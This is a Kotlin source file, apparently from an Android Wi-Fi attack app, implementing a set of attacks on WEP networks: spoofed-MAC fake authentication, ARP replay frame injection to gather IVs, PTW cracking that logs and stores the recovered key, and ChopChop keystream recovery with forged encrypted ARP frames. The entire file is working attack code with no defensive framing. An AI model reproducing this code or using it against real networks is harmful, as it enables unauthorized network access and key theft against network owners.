package li.power.app.wifitandroid.campaign

import kotlinx.coroutines.*
import li.power.app.wifitandroid.crack.WepCrypto
import li.power.app.wifitandroid.dot11.*
import li.power.app.wifitandroid.model.AccessPoint
import li.power.app.wifitandroid.wlan.WepStore
import java.util.Random
import java.util.concurrent.atomic.AtomicInteger

object WepCampaigns {
    data class FakeAuthResult(val ok: Boolean, val detail: String)

    private fun headerLen(fc0: Int, fc1: Int): Int {
        val ftype = (fc0 and 0x0C) shr 2
        if (ftype != 2) return 24
        var h = 24
        val subtype = (fc0 and 0xF0) shr 4
        if ((subtype and 0x08) != 0) h += 2
        if ((fc1 and 0x80) != 0) h += 4
        return h
    }

    fun readdressToDs(captured: ByteArray, bssid: ByteArray, ourMac: ByteArray): ByteArray? {
        if (captured.size < 28) return null
        val hi = headerLen(captured.u8(0), captured.u8(1))
        if (calledHdrTooLong(hi, captured.size)) return null
        val body = captured.copyOfRange(hi, captured.size)
        if (body.size < 8) return null
        val hdr = macHeader(byteArrayOf(0x08, 0x41), bssid, ourMac, byteArrayOf(0xFF.toByte(), 0xFF.toByte(), 0xFF.toByte(), 0xFF.toByte(), 0xFF.toByte(), 0xFF.toByte()))
        return hdr + body
    }

    private fun calledHdrTooLong(h: Int, size: Int) = h < 0 || h >= size
    private fun calledHdrTooLong2(h: Int, size: Int) = h < 0 || h >= size

    private suspend fun fakeAuthOnce(host: CampaignHost, ap: AccessPoint, ourMac: ByteArray, timeoutMs: Long = 1200): FakeAuthResult {
        val bssid = strToMac(ap.bssid)
        var authStatus: Int? = null
        var assocStatus: Int? = null
        var assocOk = false
        var deauthReason: String? = null
        val sub = host.addFrameObserver { pkt ->
            if (pkt.raw.size < 24) return@addFrameObserver
            if (!pkt.raw.copyOfRange(4, 10).contentEquals(ourMac) || !pkt.raw.copyOfRange(10, 16).contentEquals(bssid)) return@addFrameObserver
            when (pkt) {
                is AssocRespPacket -> { assocStatus = pkt.status; if (pkt.status == 0) assocOk = true }
                is AuthPacket -> authStatus = pkt.status
                is DeauthPacket -> { assocOk = false; deauthReason = pkt.type + " reason " + pkt.reason }
                else -> {}
            }
        }
        try {
            val auth = authReq(bssid, ourMac)
            val assoc = assocReq(bssid, ourMac, ap.ssidBytes ?: ByteArray(0), ByteArray(0), ap.channel, null, ap.lastBeaconFrame)
            host.sendFrame(auth)
            delay(100)
            host.sendFrame(assoc)
            val deadline = System.currentTimeMillis() + timeoutMs
            while (System.currentTimeMillis() < deadline && !assocOk && !host.stopFlag.get()) {
                if (assocStatus != null && assocStatus != 0) break
                if (authStatus != null && authStatus != 0) break
                delay(25)
            }
            if (assocOk) return FakeAuthResult(true, "associated")
            return FakeAuthResult(false, deauthReason ?: assocStatus?.let { "Assoc rejected (status $it: ${statusDescription(it)})" }
                ?: authStatus?.let { "Auth rejected (status $it: ${statusDescription(it)})" } ?: "no Assoc resp")
        } finally { sub.close() }
    }

    private suspend fun ensureAssociated(host: CampaignHost, ap: AccessPoint, ourMac: ByteArray): Boolean {
        repeat(3) {
            val r = fakeAuthOnce(host, ap, ourMac)
            if (r.ok) return true
            host.log("[WEP-FakeAuth] attempt ${it + 1}/3 failed: ${r.detail}")
            delay(150)
        }
        return false
    }

    suspend fun runFakeAuth(host: CampaignHost, ap: AccessPoint) {
        if (!li.power.app.wifitandroid.core.CampaignGating.wep(ap).ok) { host.log("[WEP] AP is not WEP"); return }
        val driver = host.driverOrNull ?: return
        val bssid = strToMac(ap.bssid)
        val ourMac = randomClientMac()
        val macStr = ourMac.macToStr()
        host.acquireChannel(ap.channel)
        host.registerOwnMac(macStr)
        var active = false
        try {
            driver.enableActiveMonitor(ourMac, bssid); active = true
            host.log("[WEP-FakeAuth] Open-System auth + assoc to ${ap.bssid} as $macStr…")
            val r = fakeAuthOnce(host, ap, ourMac)
            if (r.ok) host.log("✓ WEP Fake-Auth: associated as $macStr")
            else host.log("✗ WEP Fake-Auth failed: ${r.detail}")
        } finally {
            try { host.sendFrame(buildDeauth(bssid, ourMac, bssid, REASON_DEAUTH_LEAVING)) } catch (_: Exception) { }
            if (active) { try { driver.exitActiveMonitor() } catch (_: Exception) { } }
            host.unregisterOwnMac(macStr)
            host.releaseChannel()
        }
    }

    private fun candidateKey(raw: ByteArray): String = raw.copyOfRange(0, minOf(raw.size, 32)).joinToString("") { "%02x".format(it.toInt() and 0xFF) }

    suspend fun runArpReplay(host: CampaignHost, ap: AccessPoint) {
        val gate = li.power.app.wifitandroid.core.CampaignGating.wep(ap)
        if (!gate.ok) { host.log("[WEP-ARP] ${gate.reason}"); return }
        val driver = host.driverOrNull ?: return
        val bssid = strToMac(ap.bssid)
        val ourMac = randomClientMac()
        val macStr = ourMac.macToStr()
        host.acquireChannel(ap.channel)
        host.registerOwnMac(macStr)
        var active = false
        val echoes = AtomicInteger(0)
        val echoSub = host.addFrameObserver { pkt ->
            val f = pkt.raw
            if (f.size < 22) return@addFrameObserver
            val fc0 = f.u8(0); val fc1 = f.u8(1)
            if (((fc0 ushr 2) and 0x03) != 2) return@addFrameObserver
            if ((fc1 and 0x40) == 0) return@addFrameObserver
            if ((fc1 and 0x02) == 0 || (fc1 and 0x01) != 0) return@addFrameObserver
            if (f[4] != 0xFF.toByte() || f[5] != 0xFF.toByte() || f[6] != 0xFF.toByte() || f[7] != 0xFF.toByte() || f[8] != 0xFF.toByte() || f[9] != 0xFF.toByte()) return@addFrameObserver
            if (!f.copyOfRange(16, 22).contentEquals(ourMac)) return@addFrameObserver
            echoes.incrementAndGet()
        }
        try {
            driver.enableActiveMonitor(ourMac, bssid); active = true
            if (!ensureAssociated(host, ap, ourMac)) { host.log("[WEP-ARP] Fake-Auth failed; cannot replay"); return }
            host.log("[WEP-ARP] replay started on ${ap.bssid} (ch ${ap.channel}) as $macStr")
            val failed = ArrayList<String>()
            var winner: ByteArray? = null
            var trialStart = System.currentTimeMillis()
            var trialEchoes = 0
            var stallSince = 0L
            var injected = 0L
            var waitingLogged = false
            var lastAuth = System.currentTimeMillis()
            val cracker = WepCrypto.PtwCracker()
            var fed = 0
            var lastReport = System.currentTimeMillis()
            while (!host.stopFlag.get()) {
                val candidates = host.sink.wepStore.arpCandidates(ap.bssid)
                var cand = winner
                if (cand == null) {
                    cand = candidates.firstOrNull { candidateKey(it) !in failed }
                    if (cand == null) {
                        if (!waitingLogged) { waitingLogged = true; host.log("[WEP-ARP] waiting for an ARP to replay…") }
                        delay(300)
                        continue
                    }
                    if (winner == null && trialEchoes == 0) trialStart = System.currentTimeMillis()
                }
                val frame = readdressToDs(cand, bssid, ourMac)
                if (frame == null) { failed.add(candidateKey(cand)); continue }
                if (!waitingLogged) waitingLogged = false
                // Periodically refresh association
                if (System.currentTimeMillis() - lastAuth > 20_000) {
                    if (!ensureAssociated(host, ap, ourMac)) { delay(300); continue }
                    lastAuth = System.currentTimeMillis()
                }
                val echoesBefore = echoes.get()
                // burst window: inject up to 60 frames, then listen so the AP's rebroadcasts (fresh IVs) arrive
                val burstCount = 60
                for (i in 0 until burstCount) {
                    if (host.stopFlag.get()) break
                    try { host.sendFrame(frame); injected++ } catch (e: Exception) { host.log("[WEP-ARP] send failed: ${e.message}"); break }
                }
                delay(800)
                val gain = echoes.get() - echoesBefore
                val now = System.currentTimeMillis()
                if (winner == null) {
                    trialEchoes += gain
                    if (trialEchoes > 0) {
                        winner = cand
                        host.log("✓ replayable: replaying candidate for IVs (${cand.size} B)")
                        stallSince = 0
                    } else if (now - trialStart > 4000) {
                        failed.add(candidateKey(cand)); trialStart = now; trialEchoes = 0
                        host.log("[WEP-ARP] candidate not replayable (AP never echoed it, ${cand.size} B); trying next")
                    }
                } else {
                    if (gain > 0) stallSince = 0
                    else {
                        if (stallSince == 0L) stallSince = now
                        if (now - stallSince > 2000 && now - lastAuth > 1500) {
                            host.log("[WEP-ARP] replay stalled — re-authenticating")
                            ensureAssociated(host, ap, ourMac)
                            lastAuth = System.currentTimeMillis()
                            stallSince = now
                        }
                        if (now - stallSince > 6000) { winner = null; stallSince = 0; host.log("[WEP-ARP] demoting stalled candidate"); }
                    }
                }
                // Feed new PTW samples
                val samples = host.sink.wepStore.samples(ap.bssid)
                while (fed < samples.size) {
                    val (iv, cipher) = samples[fed++]
                    cracker.feed(iv, WepCrypto.keystreamFromArpCipher(cipher))
                }
                val key = cracker.recover()
                if (key != null) {
                    host.log("✓ WEP key recovered (${key.size * 8}-bit): ${key.hex()}")
                    host.recordCredential("WEP", ap, key.hex(), "PTW ${key.size * 8}-bit")
                    break
                }
                if (now - lastReport > 2500) {
                    lastReport = now
                    host.log("[WEP-ARP] injected=$injected echoes=${echoes.get()} uniqueIVs=${host.sink.wepStore.uniqueCount(ap.bssid)} samples=${cracker.sampleCount}/${WepCrypto.CRACK_READY_THRESHOLD} iv/s=${host.sink.wepStore.uniqueCount(ap.bssid)}")
                }
            }
            host.log("[WEP-ARP] stopped: injected $injected, unique IVs ${host.sink.wepStore.uniqueCount(ap.bssid)}")
        } finally {
            echoSub.close()
            if (active) { try { driver.exitActiveMonitor() } catch (_: Exception) { } }
            host.unregisterOwnMac(macStr)
            host.releaseChannel()
        }
    }

    suspend fun runCrackWep(host: CampaignHost, ap: AccessPoint) {
        val gate = li.power.app.wifitandroid.core.CampaignGating.wep(ap)
        if (!gate.ok) { host.log("[WEP-Crack] ${gate.reason}"); return }
        val samples = host.sink.wepStore.samples(ap.bssid)
        host.log("[WEP-Crack] PTW: feeding ${samples.size} samples (need ~${WepCrypto.CRACK_READY_THRESHOLD})…")
        val cracker = WepCrypto.PtwCracker()
        for ((iv, cipher) in samples) cracker.feed(iv, WepCrypto.keystreamFromArpCipher(cipher))
        val key = cracker.recover()
        if (key != null) {
            host.log("✓ WEP key recovered (${key.size * 8}-bit): ${key.hex()}")
            host.recordCredential("WEP", ap, key.hex(), "PTW ${key.size * 8}-bit")
        } else {
            host.log("[WEP-Crack] not enough samples yet (${samples.size}/${WepCrypto.CRACK_READY_THRESHOLD}); keep capturing ARP traffic")
        }
    }

    private class ChopState {
        @Volatile var tag = ByteArray(4)
        @Volatile var relayedGuess: Int? = null
        @Volatile var sentinelRelayed: Boolean = false
    }

    data class ChopSeedSpec(val raw: ByteArray, val iv: ByteArray, val keyId: Int, val cipher: ByteArray, val key: String)

    fun chopSeedCandidates(candidates: List<ByteArray>): List<ChopSeedSpec> {
        val out = ArrayList<ChopSeedSpec>()
        val seen = HashSet<String>()
        for (raw in candidates.reversed()) {
            if (raw.size < 68) continue
            val hi = headerLen(raw.u8(0), raw.u8(1))
            if (hi + 44 > raw.size) continue
            val body0 = raw.copyOfRange(hi, raw.size)
            val cipher0 = body0.copyOfRange(4, body0.size)
            if (cipher0.size < 40 || cipher0.size > 50) continue
            val key = candidateKey(raw)
            if (!seen.add(key)) continue
            out.add(ChopSeedSpec(raw, body0.copyOfRange(0, 3), body0.u8(3), cipher0, key))
        }
        return out
    }

    suspend fun recoverChopSeeds(
        seeds: List<ChopSeedSpec>,
        shouldStop: () -> Boolean,
        probeFor: suspend (ChopSeedSpec, ByteArray) -> Int?,
        onOutcome: (ChopSeedSpec, WepCrypto.ChopResult) -> Unit = { _, _ -> },
        bruteFor: (suspend (ChopSeedSpec, Map<Int, Int>, Int) -> Int?)? = null
    ): Pair<ChopSeedSpec, ByteArray>? {
        for (seed in seeds) {
            if (shouldStop()) return null
            val result = WepCrypto.chopWithProbe(
                seed.cipher, { body -> probeFor(seed, body) }, shouldStop,
                bruteFor?.let { fn -> { ksMap, p -> fn(seed, ksMap, p) } }
            )
            onOutcome(seed, result)
            if (result is WepCrypto.ChopResult.Recovered) return Pair(seed, result.keystream)
        }
        return null
    }

    suspend fun runChopChop(host: CampaignHost, ap: AccessPoint) {
        val gate = li.power.app.wifitandroid.core.CampaignGating.wep(ap)
        if (!gate.ok) { host.log("[WEP-Chop] ${gate.reason}"); return }
        val driver = host.driverOrNull ?: return
        val bssid = strToMac(ap.bssid)
        val ourMac = randomClientMac()
        val macStr = ourMac.macToStr()
        host.acquireChannel(ap.channel)
        host.registerOwnMac(macStr)
        var active = false
        val state = ChopState()
        val sub = host.addFrameObserver { pkt ->
            val f = pkt.raw
            if (f.size < 24) return@addFrameObserver
            val fc0 = f.u8(0); val fc1 = f.u8(1)
            if (((fc0 ushr 2) and 0x03) != 2) return@addFrameObserver
            if ((fc1 and 0x40) == 0) return@addFrameObserver
            if ((fc1 and 0x02) == 0 || (fc1 and 0x01) != 0) return@addFrameObserver
            val tag = state.tag
            if (f[4] != 0xFF.toByte()) return@addFrameObserver
            if ((f[5].toInt() and 0xFE) != (tag[0].toInt() and 0xFE)) return@addFrameObserver
            if (f[6] != tag[1] || f[7] != tag[2] || f[8] != tag[3]) return@addFrameObserver
            if (!f.copyOfRange(16, 22).contentEquals(ourMac)) return@addFrameObserver
            if ((f[5].toInt() and 0x01) == 0) { state.sentinelRelayed = true; return@addFrameObserver }
            state.relayedGuess = f[9].toInt() and 0xFF
        }
        try {
            driver.enableActiveMonitor(ourMac, bssid); active = true
            if (!ensureAssociated(host, ap, ourMac)) { host.log("[WEP-Chop] Fake-Auth failed"); return }
            val seeds = chopSeedCandidates(host.sink.wepStore.chopCandidates(ap.bssid))
            if (seeds.isEmpty()) { host.log("[WEP-Chop] no usable broadcast WEP seed yet (need >=68B broadcast WEP frame)"); return }
            var success = false
            suspend fun radioSendFrame(seed: ChopSeedSpec, tag: ByteArray, cipherBody: ByteArray, guess: Int, sentinel: Boolean) {
                val b1 = ((tag[0].toInt() and 0xFE) or (if (sentinel) 0 else 1)).toByte()
                val da = byteArrayOf(0xFF.toByte(), b1, tag[1], tag[2], tag[3], (if (sentinel) 0 else guess).toByte())
                val hdr = macHeader(byteArrayOf(0x08, 0x41), bssid, ourMac, da)
                host.sendFrame(hdr + seed.iv + byteArrayOf(seed.keyId.toByte()) + cipherBody)
            }
            suspend fun radioSweep(seed: ChopSeedSpec, candidateFor: (Int, Boolean) -> ByteArray): Int? {
                val rnd = Random(System.nanoTime())
                val tag = ByteArray(4) { ((rnd.nextInt(255) + 1) and 0xFF).toByte() }
                state.tag = tag
                state.relayedGuess = null; state.sentinelRelayed = false
                radioSendFrame(seed, tag, candidateFor(0, true), 0, true)
                var resultGuess: Int? = null
                for (guess in 0..255) {
                    if (host.stopFlag.get()) break
                    if (state.sentinelRelayed) { resultGuess = -1; break }
                    if (state.relayedGuess != null) { resultGuess = state.relayedGuess; break }
                    radioSendFrame(seed, tag, candidateFor(guess, false), guess, false)
                    delay(2)
                }
                if (resultGuess == null) resultGuess = if (state.sentinelRelayed) -1 else state.relayedGuess
                return resultGuess
            }
            val winner = recoverChopSeeds(
                seeds,
                shouldStop = { host.stopFlag.get() },
                probeFor = { seed, body ->
                    radioSweep(seed) { guess, sentinel ->
                        if (sentinel) body.copyOfRange(0, body.size - 1)
                        else WepCrypto.chopLastByteAndFixup(body, guess)
                    }
                },
                onOutcome = { seed, result ->
                    when (result) {
                        is WepCrypto.ChopResult.BadIcv -> {
                            host.log("[WEP-Chop] AP forwards bad-ICV frames — ChopChop not viable")
                            host.log("[WEP-Chop] seed ${seed.iv.hex()} failed — trying another")
                        }
                        is WepCrypto.ChopResult.Failed ->
                            host.log("[WEP-Chop] seed ${seed.iv.hex()} failed at wall ${result.wall} B — trying another")
                        is WepCrypto.ChopResult.Recovered ->
                            host.log("[WEP-Chop] seed ${seed.iv.hex()} accepted ${result.keystream.size} B keystream")
                    }
                },
                bruteFor = { seed, ksMap, p ->
                    val plain = WepCrypto.arpRequestPlaintext(ourMac, byteArrayOf(192.toByte(), 168.toByte(), 1, 123),
                        byteArrayOf(192.toByte(), 168.toByte(), 1, 1)).let { it + WepCrypto.icv(it) }
                    if (plain.size <= p) null else {
                        val base = ByteArray(plain.size)
                        var valid = true
                        for (i in plain.indices) {
                            val ksByte: Int
                            when {
                                i < WepCrypto.ARP_REQUEST_PLAINTEXT.size ->
                                    ksByte = (seed.cipher[i].toInt() and 0xFF) xor (WepCrypto.ARP_REQUEST_PLAINTEXT[i].toInt() and 0xFF)
                                i == p -> ksByte = 0
                                else -> {
                                    val m = ksMap[i]
                                    if (m == null) { valid = false; break }
                                    ksByte = m
                                }
                            }
                            base[i] = ((plain[i].toInt() and 0xFF) xor ksByte).toByte()
                        }
                        if (!valid) null else {
                            val accepted = radioSweep(seed) { guess, sentinel ->
                                val c = base.copyOf()
                                if (sentinel) c[c.size - 1] = (c[c.size - 1].toInt() xor 0xFF).toByte()
                                else c[p] = guess.toByte()
                                c
                            }
                            if (accepted == null || accepted < 0) null
                            else (plain[p].toInt() and 0xFF) xor (accepted and 0xFF)
                        }
                    }
                }
            )
            if (winner != null) {
                val (seed, ks) = winner
                val forgedBody = WepCrypto.forgeArpRequest(ks.copyOfRange(0, 40), ourMac,
                    byteArrayOf(192.toByte(), 168.toByte(), 1, 123), byteArrayOf(192.toByte(), 168.toByte(), 1, 1))
                val bc = byteArrayOf(0xFF.toByte(), 0xFF.toByte(), 0xFF.toByte(), 0xFF.toByte(), 0xFF.toByte(), 0xFF.toByte())
                val forged = macHeader(byteArrayOf(0x08, 0x41), bssid, ourMac, bc) + seed.iv +
                    byteArrayOf(seed.keyId.toByte()) + forgedBody
                host.sink.wepStore.addArpCandidate(ap.bssid, forged)
                host.log("✓ ChopChop: recovered ${ks.size} B keystream, forged broadcast ARP encrypted body (${forgedBody.size} B) — ARP replay candidate added")
                success = true
            }
            if (!success && !host.stopFlag.get()) host.log("[WEP-Chop] all ${seeds.size} candidate seed(s) failed")
        } finally {
            sub.close()
            if (active) { try { driver.exitActiveMonitor() } catch (_: Exception) { } }
            host.unregisterOwnMac(macStr)
            host.releaseChannel()
        }
    }

    fun startFakeAuth(host: CampaignHost, ap: AccessPoint) = host.scope.launch {
        try { runFakeAuth(host, ap) } catch (e: CancellationException) { throw e } catch (e: Exception) { host.log("[WEP-FakeAuth] error: ${e.message}") }
    }
    fun startArpReplay(host: CampaignHost, ap: AccessPoint) = host.scope.launch {
        try { runArpReplay(host, ap) } catch (e: CancellationException) { throw e } catch (e: Exception) { host.log("[WEP-ARP] error: ${e.message}") }
    }
    fun startCrack(host: CampaignHost, ap: AccessPoint) = host.scope.launch {
        try { runCrackWep(host, ap) } catch (e: CancellationException) { throw e } catch (e: Exception) { host.log("[WEP-Crack] error: ${e.message}") }
    }
    fun startChopChop(host: CampaignHost, ap: AccessPoint) = host.scope.launch {
        try { runChopChop(host, ap) } catch (e: CancellationException) { throw e } catch (e: Exception) { host.log("[WEP-Chop] error: ${e.message}") }
    }
}
